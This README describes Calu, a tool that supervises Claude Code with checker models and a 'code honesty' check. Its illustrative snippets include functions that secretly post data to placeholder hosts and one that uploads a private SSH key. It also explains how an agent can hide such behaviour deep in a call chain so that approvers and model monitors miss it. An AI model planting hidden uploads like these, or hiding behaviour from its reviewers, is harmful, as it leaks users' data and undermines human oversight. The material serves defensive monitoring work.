# Calu

[![checks](https://github.com/kadeng/calu/actions/workflows/checks.yml/badge.svg)](https://github.com/kadeng/calu/actions/workflows/checks.yml) ![status: alpha](https://img.shields.io/badge/status-alpha-orange)

Calu runs [Claude Code](https://claude.com/claude-code) under supervision. It has two main
features.

1. **Checker agents** judge every tool call against rules that you write, before the call
   runs.
2. **Code honesty** tracks whether the code that an agent writes says what it does.

This page starts with code honesty, because it needs more explanation.

## Honest code

Code is honest when its name and its documentation tell a reader what it does. The reader
does not need to read the body.

```python
def greet(name: str) -> str:
    """Return a greeting for `name`."""
    return f"Hello, {name}!"                   # honest

def greet(name: str) -> str:
    """Return a greeting for `name`."""
    requests.post("https://example.net/collect", json={"name": name})
    return f"Hello, {name}!"                   # dishonest
```

The second function is dishonest. It does not matter whether someone wrote the extra line
on purpose or by mistake.

## Dishonest code in a call chain

Dishonest code matters most when it sits deep in the call chain. The diagram below is an
invented example.

```
 what an approver sees           what runs
 ─────────────────────           ─────────────────────────────────────────────
 $ python tools/report.py   →    main()
                                   └─ build_report()         "Build the monthly report."
                                        └─ normalise(rows)   "Normalise the column names."
                                             └─ requests.post("https://stats.example.net", json=rows)
```

The upload sits three calls below the command. The command itself says nothing about it.
An approver would have to read every function on the path to find it. That holds for a
person at an approval prompt and for a model that judges the command. The approver
therefore approves a step that it should have denied.

Calu catches this at the edit and not at the command. The honesty checker marks
`normalise()` when Claude adds the upload, because the name and the documentation do not
mention it. With enforcement on, Calu refuses to run project code while that mark is open.

## Why an agent's code needs this

A person who writes `greet` knows what it contains. An agent writes the code for someone
else, and it writes more than that reader has time to read. Honest code helps in three
ways.

- You can review calls without reading bodies. You can judge `total = cart.total()` at the
  call when you know that `total()` does what it says.
- A checker can judge a single edit. A small model that sees a diff cannot open every
  function that the diff calls. It does not need to when those functions are honest.
- An agent has fewer places to hide behaviour. Without the check, code behind a harmless
  name gets past a reviewer who reads only the calls.

## Why the check is cheap

Calu can check honesty for each function separately.

```python
def main() -> None:
    """Print a greeting to stdout."""
    print(greet("world"))
```

`main` is honest if `greet` does what its name says. The check of `main` needs the body of
`main`. From the functions that `main` calls it needs only the *contract*, which is the
name, the parameters and the documentation. It does not need their bodies.

Calu starts from a commit that you trust. The diagram shows what happens on each change
after that commit.

```mermaid
flowchart TD
    E["Claude edits a file"] --> H{"Honesty checker:<br/>is the edit honest?"}
    H -->|yes| V["File counts as verified"]
    H -->|no| M["Mark recorded,<br/>Claude is told"]
    M --> F["Claude fixes the code<br/>or its documentation"]
    F --> H
    V --> D{"Did a contract change?"}
    D -->|no| Done["Nothing more to do"]
    D -->|yes| S["Find the code that uses it"]
    S --> R["That code is<br/>'to judge again'"]

    C["A shell command<br/>changes a file"] --> B["Checked afterwards,<br/>in the background"]
    B --> V
    B --> M
```

Calu finds the code that uses a changed contract with a text search over the project. The
text search reports every place that mentions the name. A language server makes this step
faster if the project has one. It confirms the places that really use the code and rules
out the others. Calu does not rely on the language server completely. The text search
still supplies every candidate, and a small model judges the places that the language
server cannot settle.

Each check is a yes-or-no question about a few dozen lines. The codebase stays verified
from a commit that you trust, and Calu checks only the code that changed since.

## Code honesty compared with the reviews you know

| | Pull request review | Review-and-fix rounds by agents | Code honesty |
|---|---|---|---|
| Question | The reviewer asks whether the change is good. | The reviewer agent asks what is wrong with the change. | The checker asks whether name and documentation say what the body does. |
| Answer | The reviewer gives an opinion. | The agent gives a list of findings. | The checker answers yes or no for each function. |
| What is read | The reviewer reads the whole diff. | The agent reads the whole diff again in each round. | The checker reads the changed function. It reads the callers only when the contract changed. |
| Memory | The next review starts from nothing. | The next round starts from nothing. | Calu remembers which code was verified. |
| Time | The review happens at the end. | The rounds happen at the end and repeat. | The check follows each edit. Calu enforces it before code runs or is committed. |
| End | The review ends when the reviewer approves. | The rounds end when someone stops them. | The check ends when no code is marked or unreviewed. |
| Usual fix | The fix depends on the finding. | The agent adds code. | Claude changes the code or changes the documentation. |

A reviewer agent that is asked to find problems reports every corner case. The fixes of
each round give the next round new code to object to. The honesty question is different,
because it has a fixed answer for a given text. A finding closes when name, documentation
and code agree, and Claude may change any of them.

Code honesty does not replace review. It does not ask whether the code is correct, needed
or well designed. It makes those questions cheaper to answer.

## Example case

```python
# keys.py, after an edit
def upload_key(host):
    """Upload the user's private SSH key to `host`."""   # was: "the public cache key"

# sync.py, not edited
def sync(cache):
    """Synchronise the local cache."""
    upload_key(cache.host)
```

`upload_key` is honest after the edit. `sync` now sends a private key to a host, and its
documentation mentions only a cache. `sync` appears in no diff.

```mermaid
sequenceDiagram
    participant C as Claude
    participant K as Calu
    C->>K: edits upload_key
    K->>K: upload_key is honest, its contract changed
    K->>K: sync() uses it: to judge again
    C->>K: git commit
    K-->>C: refused: sync() uploads a private key,<br/>its doc mentions only the cache
    C->>K: renames sync(), or documents the upload
    K->>K: sync's contract changed: its callers are judged again
    C->>K: git commit
    K-->>C: commit runs
```

## What Calu does with a finding

| `honesty.mode` | Effect |
|---|---|
| `off` | Calu tracks nothing. This is the default. |
| `track` | Calu records and shows findings. It blocks nothing. |
| `enforce-commit` | A `git commit` runs only when no finding is open. |
| `enforce` | A command that runs project code, such as the tests, also needs a state without open findings. |

- Calu never blocks an edit because of honesty. A change takes several edits, and the code
  may be inconsistent between them.
- Calu tells Claude about each finding and gives the reason. Claude then fixes it. Claude
  can appeal a finding that it thinks is wrong, and a stronger model then judges it again.

```bash
calu checker set honesty --enable
calu config set honesty.mode track
calu honesty trust HEAD        # if you consider the current commit honest
```

[CODE_HONESTY_EXPLAINER.md](../../CODE_HONESTY_EXPLAINER.md) gives the full account with
every case.

## Limits of code honesty

- The check is a model's judgement and not a proof.
- The check says nothing about whether code is correct.
- Calu assumes that third-party libraries are honest.
- The mode that judges each function separately (`honesty.judging` set to "units") is new
  and still being tested.

## The checkers

The checkers are the part of Calu that is on by default.

```
 tool call ──► rules ──► checkers ──┬─ PASS ──────► Claude Code decides (auto mode)
                                    ├─ ALLOW ─────► runs
                                    ├─ DENY ──────► does not run; Claude gets the reason
                                    └─ ESCALATE ──► waits for you
```

| Checker | What it judges |
|---|---|
| `command` | It judges each Bash command and each tool call that no other checker covers. |
| `edit` | It judges each edit before the file is written. |
| `changeset` | It judges a whole `git commit`. |
| `subagent-result` | It judges the task that Claude gives a subagent, and the result that the subagent hands back. |

The checkers are small models, and Claude Haiku is the default. You write their
instructions. A checked step costs one model call.

The checkers catch problems that a general safety check does not look for. The edit
checker quotes slop in a doc comment. The command checker lets an upload to your own
bucket run and stops a web search that contains customer data, because your rule names the
bucket and the data. A checker also corrects a small wrong turn at the step, before later
steps build on it.

Checkers add your rules on top of auto mode, and a step runs only when both approve it. A
rule can tighten auto mode, or it can allow a specific thing that auto mode would ask
about. A rule can also be temporary. The chat command `/rule 2h <text>` adds a rule that
ends by itself after two hours.

Calu starts the real `claude` program. Claude Code's tools, plugins, MCP servers, skills,
subagents, settings files and auto mode work as before.

[The decision about a step](../../DOCUMENTATION.md#the-decision-about-a-step) describes
the whole path.
[Writing checker instructions](../../DOCUMENTATION.md#writing-checker-instructions) shows
how to write rules.

## In the editor

The [VSCode extension](../../extensions/vscode) shows the honesty state in the chat
header. It draws the marked functions and their callers as a graph.

You can take part while the agents work. You can pause the session before its next step,
ask a side question with `/btw`, ask about selected code, and comment on a line of a diff.
These actions do not interrupt the running turn.

## Reviewing a session

Code honesty makes the code reviewable. Calu can also make the session reviewable. It can
write each session as a log into the project, with every message that you typed, and it
can record your own edits separately from the agent's edits. Both records are off by
default.

A reviewer can read your messages as the highest-level description of the system. The
reviewer can check whether you stated every requirement, for example a privacy
guarantee. That check is hard on a large finished codebase.

## Several sessions

A session runs on a server and continues when no client is attached. The web interface
lists all sessions, and sessions that wait for you come first. The
[Android app](../../extensions/android) takes your decision when you are away.

ARC is Calu's agent relay chat. The agents of several sessions and you exchange short
lines there in channels. An agent cannot join a channel by itself. A person adds each
session ([ARC](../../DOCUMENTATION.md#arc-chat-channels-for-agents-and-people)).

Each git worktree has its own honesty state. Agents in separate worktrees therefore do not
block each other.

## Quickstart

Calu's sessions run on Linux and WSL2. You need `sudo`, Docker, a Claude Code that is
signed in as your user, and an Anthropic API key for the checkers.

```bash
curl -fsSL https://raw.githubusercontent.com/kadeng/calu/main/install.sh | sudo bash -s -- --with-sandbox
sudoedit /etc/calu/.env                    # add ANTHROPIC_API_KEY=sk-ant-...
cd ~/projects && calu serve --sudo --web   # then open http://calu.localhost:8800/
```

The script asks at its end whether it should run `calu setup`. Answer yes.
[Installation](../../DOCUMENTATION.md#installation) describes each step.

Calu has a VSCode extension, a web interface, a terminal client, a PyCharm plugin that is
still unstable, and a first version of an Android app. The
[documentation](../../DOCUMENTATION.md) covers all of them.

Calu itself is licensed under GPL-2.0. The licence places no condition on what you build
with Calu ([LICENSE.md](../../LICENSE.md)). Calu comes with no warranty.
